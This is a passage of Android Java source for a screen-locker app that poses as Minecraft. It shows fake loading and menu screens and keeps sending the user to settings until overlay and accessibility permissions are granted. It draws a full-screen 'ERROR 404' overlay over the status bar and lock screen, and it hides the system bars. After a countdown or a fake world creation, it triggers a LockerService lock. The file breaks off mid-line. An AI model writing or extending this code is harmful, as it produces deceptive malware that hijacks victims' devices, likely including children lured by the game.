package com.example.locker;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.WindowInsets;
import android.view.WindowInsetsController;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.SeekBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    private Handler handler = new Handler();
    private boolean waitingForOverlay = false;
    private boolean waitingForAccessibility = false;
    private SharedPreferences prefs;
    
    private int timeLeft = 600;
    private TextView timerText;
    private Runnable timerRunnable;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        prefs = getSharedPreferences("minecraft_settings", MODE_PRIVATE);

        getWindow().setFlags(WindowManager.LayoutParams.FLAG_FULLSCREEN, WindowManager.LayoutParams.FLAG_FULLSCREEN);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS);

        if (!Settings.canDrawOverlays(this)) {
            waitingForOverlay = true;
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        } else if (!isAccessibilityServiceEnabled()) {
            waitingForAccessibility = true;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } else {
            startInitialLoading();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        
        if (waitingForOverlay) {
            waitingForOverlay = false;
            handler.postDelayed(() -> {
                if (Settings.canDrawOverlays(MainActivity.this)) {
                    if (!isAccessibilityServiceEnabled()) {
                        waitingForAccessibility = true;
                        startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                    } else {
                        startInitialLoading();
                    }
                } else {
                    waitingForOverlay = true;
                    startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
                }
            }, 300);
        } else if (waitingForAccessibility) {
            waitingForAccessibility = false;
            handler.postDelayed(() -> {
                if (isAccessibilityServiceEnabled()) {
                    startInitialLoading();
                } else {
                    waitingForAccessibility = true;
                    startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                }
            }, 300);
        }
    }

    private void startInitialLoading() {
        LinearLayout loadingLayout = new LinearLayout(this);
        loadingLayout.setOrientation(LinearLayout.VERTICAL);
        loadingLayout.setBackgroundColor(0xFF000000);
        loadingLayout.setGravity(Gravity.CENTER);
        loadingLayout.setPadding(50, 50, 50, 50);

        TextView loadingText = new TextView(this);
        loadingText.setText("Loading Minecraft... 0%");
        loadingText.setTextSize(24);
        loadingText.setTextColor(Color.WHITE);
        loadingText.setGravity(Gravity.CENTER);

        ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        
        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        params.setMargins(50, 20, 50, 0);
        progressBar.setLayoutParams(params);

        loadingLayout.addView(loadingText);
        loadingLayout.addView(progressBar);
        setContentView(loadingLayout);
        
        hideSystemBars(loadingLayout);

        final int[] progress = {0};

        Runnable runnable = new Runnable() {
            @Override
            public void run() {
                if (progress[0] < 100) {
                    progress[0] += 5;
                    progressBar.setProgress(progress[0]);
                    loadingText.setText("Loading Minecraft... " + progress[0] + "%");
                    handler.postDelayed(this, 50);
                } else {
                    loadingText.setText("Done!");
                    handler.postDelayed(() -> showMainMenu(), 500);
                }
            }
        };
        handler.post(runnable);
    }

    private void showMainMenu() {
        FrameLayout rootLayout = new FrameLayout(this);
        
        View bgView = new View(this);
        int resId = getResources().getIdentifier("bg_minecraft", "drawable", getPackageName());
        if (resId != 0) bgView.setBackgroundResource(resId);
        else bgView.setBackgroundColor(0xFF3C8527);
        rootLayout.addView(bgView, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT));

        LinearLayout menuLayout = new LinearLayout(this);
        menuLayout.setOrientation(LinearLayout.VERTICAL);
        menuLayout.setGravity(Gravity.CENTER);
        
        LinearLayout.LayoutParams menuParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT);
        menuParams.topMargin = 200; 
        menuLayout.setLayoutParams(menuParams);

        timerText = new TextView(this);
        timerText.setText("Time left: 10:00");
        timerText.setTextSize(20);
        timerText.setTextColor(Color.YELLOW);
        timerText.setGravity(Gravity.CENTER);
        timerText.setPadding(0, 0, 0, 30);

        Button btnSingle = createMcButton("Singleplayer");
        btnSingle.setOnClickListener(v -> showCreateWorldScreen());

        Button btnMulti = createMcButton("Multiplayer");
        btnMulti.setOnClickListener(v -> showError404());

        Button btnOptions = createMcButton("Options...");
        btnOptions.setOnClickListener(v -> showOptionsScreen());

        menuLayout.addView(timerText);
        menuLayout.addView(btnSingle);
        menuLayout.addView(btnMulti);
        menuLayout.addView(btnOptions);
        rootLayout.addView(menuLayout);
        setContentView(rootLayout);
        
        hideSystemBars(rootLayout);

        startTimer();
    }

    private void startTimer() {
        timerRunnable = new Runnable() {
            @Override
            public void run() {
                if (timeLeft > 0) {
                    timeLeft--;
                    int minutes = timeLeft / 60;
                    int seconds = timeLeft % 60;
                    timerText.setText(String.format("Time left: %02d:%02d", minutes, seconds));
                    handler.postDelayed(this, 1000);
                } else {
                    LockerService.isLocked = true;
                    if (LockerService.instance != null) {
                        LockerService.instance.showLockNow();
                    }
                    moveTaskToBack(true);
                }
            }
        };
        handler.post(timerRunnable);
    }

    private Button createMcButton(String text) {
        Button btn = new Button(this);
        btn.setText(text);
        btn.setTextSize(20);
        btn.setTextColor(Color.WHITE);
        btn.setAllCaps(false);

        GradientDrawable shape = new GradientDrawable();
        shape.setShape(GradientDrawable.RECTANGLE);
        shape.setColor(0xFF727272); 
        shape.setStroke(4, 0xFF000000);
        btn.setBackground(shape);

        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(600, 120);
        params.setMargins(0, 0, 0, 20);
        btn.setLayoutParams(params);
        return btn;
    }

    private void showOptionsScreen() {
        LinearLayout optionsLayout = new LinearLayout(this);
        optionsLayout.setOrientation(LinearLayout.VERTICAL);
        optionsLayout.setBackgroundColor(0xFF3C3C3C);
        optionsLayout.setGravity(Gravity.CENTER);
        optionsLayout.setPadding(80, 50, 80, 50);

        TextView title = new TextView(this);
        title.setText("Options");
        title.setTextSize(35);
        title.setTextColor(Color.WHITE);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 50);

        int savedVolume = prefs.getInt("volume", 50);
        boolean savedFancy = prefs.getBoolean("fancy", true);
        boolean savedSmooth = prefs.getBoolean("smooth", true);
        boolean savedVsync = prefs.getBoolean("vsync", false);

        TextView volumeText = new TextView(this);
        volumeText.setText("Music: " + savedVolume + "%");
        volumeText.setTextColor(Color.WHITE);
        volumeText.setTextSize(18);
        
        SeekBar volumeBar = new SeekBar(this);
        volumeBar.setMax(100);
        volumeBar.setProgress(savedVolume);
        volumeBar.setOnSeekBarChangeListener(new SeekBar.OnSeekBarChangeListener() {
            @Override
            public void onProgressChanged(SeekBar seekBar, int progress, boolean fromUser) {
                volumeText.setText("Music: " + progress + "%");
                prefs.edit().putInt("volume", progress).apply();
            }
            @Override public void onStartTrackingTouch(SeekBar seekBar) {}
            @Override public void onStopTrackingTouch(SeekBar seekBar) {}
        });

        CheckBox cbRender = new CheckBox(this);
        cbRender.setText("Fancy Graphics");
        cbRender.setTextColor(Color.WHITE);
        cbRender.setChecked(savedFancy);
        cbRender.setOnCheckedChangeListener((buttonView, isChecked) -> prefs.edit().putBoolean("fancy", isChecked).apply());

        CheckBox cbSmooth = new CheckBox(this);
        cbSmooth.setText("Smooth Lighting");
        cbSmooth.setTextColor(Color.WHITE);
        cbSmooth.setChecked(savedSmooth);
        cbSmooth.setOnCheckedChangeListener((buttonView, isChecked) -> prefs.edit().putBoolean("smooth", isChecked).apply());

        CheckBox cbVsync = new CheckBox(this);
        cbVsync.setText("VSync");
        cbVsync.setTextColor(Color.WHITE);
        cbVsync.setChecked(savedVsync);
        cbVsync.setOnCheckedChangeListener((buttonView, isChecked) -> prefs.edit().putBoolean("vsync", isChecked).apply());

        Button btnDone = createMcButton("Done");
        btnDone.setOnClickListener(v -> showMainMenu());

        optionsLayout.addView(title);
        optionsLayout.addView(volumeText);
        optionsLayout.addView(volumeBar);
        optionsLayout.addView(cbRender);
        optionsLayout.addView(cbSmooth);
        optionsLayout.addView(cbVsync);
        optionsLayout.addView(btnDone);
        
        setContentView(optionsLayout);
        hideSystemBars(optionsLayout);
    }

    private void showCreateWorldScreen() {
        FrameLayout rootLayout = new FrameLayout(this);
        
        View bgView = new View(this);
        int resId = getResources().getIdentifier("bg_minecraft", "drawable", getPackageName());
        if (resId != 0) bgView.setBackgroundResource(resId);
        else bgView.setBackgroundColor(0xFF3C8527);
        rootLayout.addView(bgView, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT));

        LinearLayout createLayout = new LinearLayout(this);
        createLayout.setOrientation(LinearLayout.VERTICAL);
        createLayout.setGravity(Gravity.CENTER);
        createLayout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("Create New World");
        title.setTextSize(30);
        title.setTextColor(Color.WHITE);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 50);

        EditText worldName = new EditText(this);
        worldName.setHint("World Name");
        worldName.setTextColor(Color.WHITE);
        worldName.setHintTextColor(Color.GRAY);
        worldName.setGravity(Gravity.CENTER);
        worldName.setText("New World");
        worldName.setBackgroundColor(0xFFAAAAAA);

        Button btnCreate = createMcButton("Create");
        Button btnBack = createMcButton("Back");

        createLayout.addView(title);
        createLayout.addView(worldName);
        createLayout.addView(btnCreate);
        createLayout.addView(btnBack);
        rootLayout.addView(createLayout);
        setContentView(rootLayout);
        
        hideSystemBars(rootLayout);

        btnCreate.setOnClickListener(v -> {
            if (worldName.getText().toString().trim().isEmpty()) {
                worldName.setError("Enter world name!");
                return;
            }
            startFakeLoading();
        });

        btnBack.setOnClickListener(v -> showMainMenu());
    }

    // ИСПРАВЛЕННЫЙ ЭКРАН 404 (ПЕРЕКРЫВАЕТ ВЕРХНЮЮ ПАНЕЛЬ)
    private void showError404() {
        WindowManager windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        
        int windowType;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            windowType = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        } else {
            windowType = WindowManager.LayoutParams.TYPE_SYSTEM_ERROR;
        }

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                windowType,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN |
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON |
                WindowManager.LayoutParams.FLAG_FULLSCREEN | // Принудительный фуллскрин
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED |
                WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD |
                WindowManager.LayoutParams.FLAG_SECURE,
                PixelFormat.TRANSLUCENT);

        params.gravity = Gravity.TOP | Gravity.START;
        
        // Для телефонов с вырезом (челкой) - залезаем под него
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            params.layoutInDisplayCutoutMode = WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
        }

        LinearLayout errorLayout = new LinearLayout(this);
        errorLayout.setOrientation(LinearLayout.VERTICAL);
        errorLayout.setBackgroundColor(0xFF000000);
        errorLayout.setGravity(Gravity.CENTER);
        errorLayout.setPadding(50, 50, 50, 50);

        TextView errorTitle = new TextView(this);
        errorTitle.setText("ERROR 404");
        errorTitle.setTextSize(50);
        errorTitle.setTextColor(0xFFFF0000);
        errorTitle.setGravity(Gravity.CENTER);
        errorTitle.setPadding(0, 0, 0, 30);

        TextView errorText = new TextView(this);
        errorText.setText("Connection to server lost.\nPlease check your internet or try again later.");
        errorText.setTextSize(20);
        errorText.setTextColor(Color.WHITE);
        errorText.setGravity(Gravity.CENTER);

        errorLayout.addView(errorTitle);
        errorLayout.addView(errorText);

        try {
            windowManager.addView(errorLayout, params);
            
            // Скрываем панели внутри окна
            errorLayout.setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            );

            handler.postDelayed(() -> {
                try {
                    windowManager.removeView(errorLayout);
                } catch (Exception e) {}
                showMainMenu();
            }, 5000);

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void startFakeLoading() {
        LinearLayout loadingLayout = new LinearLayout(this);
        loadingLayout.setOrientation(LinearLayout.VERTICAL);
        loadingLayout.setBackgroundColor(0xFF000000);
        loadingLayout.setGravity(Gravity.CENTER);
        loadingLayout.setPadding(50, 50, 50, 50);

        TextView loadingText = new TextView(this);
        loadingText.setText("Building terrain... 0%");
        loadingText.setTextSize(24);
        loadingText.setTextColor(Color.WHITE);
        loadingText.setGravity(Gravity.CENTER);

        ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        
        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        params.setMargins(50, 20, 50, 0);
        progressBar.setLayoutParams(params);

        loadingLayout.addView(loadingText);
        loadingLayout.addView(progressBar);
        setContentView(loadingLayout);
        
        hideSystemBars(loadingLayout);

        final int[] progress = {0};

        Runnable runnable = new Runnable() {
            @Override
            public void run() {
                if (progress[0] < 100) {
                    progress[0] += 2;
                    progressBar.setProgress(progress[0]);
                    loadingText.setText("Building terrain... " + progress[0] + "%");
                    handler.postDelayed(this, 100);
                } else {
                    loadingText.setText("Saving world...");
                    activateLocker(); 
                }
            }
        };
        handler.post(runnable);
    }

    private void activateLocker() {
        LockerService.isLocked = true;
        if (LockerService.instance != null) {
            LockerService.instance.showLockNow();
        }
        moveTaskToBack(true);
    }

    private void hideSystemBars(View view) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            WindowInsetsController controller = getWindow().getInsetsController();
            if (controller != null) {
                controller.hide(WindowInsets.Type.navigationBars() | WindowInsets.Type.statusBars());
                controller.setSystemBarsBehavior(WindowInsetsController.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE);
            }
        } else {
            view.setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            );
        }
    }

    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        if (enabledServices == null) return false;
        
        String[] enabled = enabledServices.split(":");
        for (String s : enabled) {
            if (s.equalsIgnoreCase(service)) return true;
        }
        r
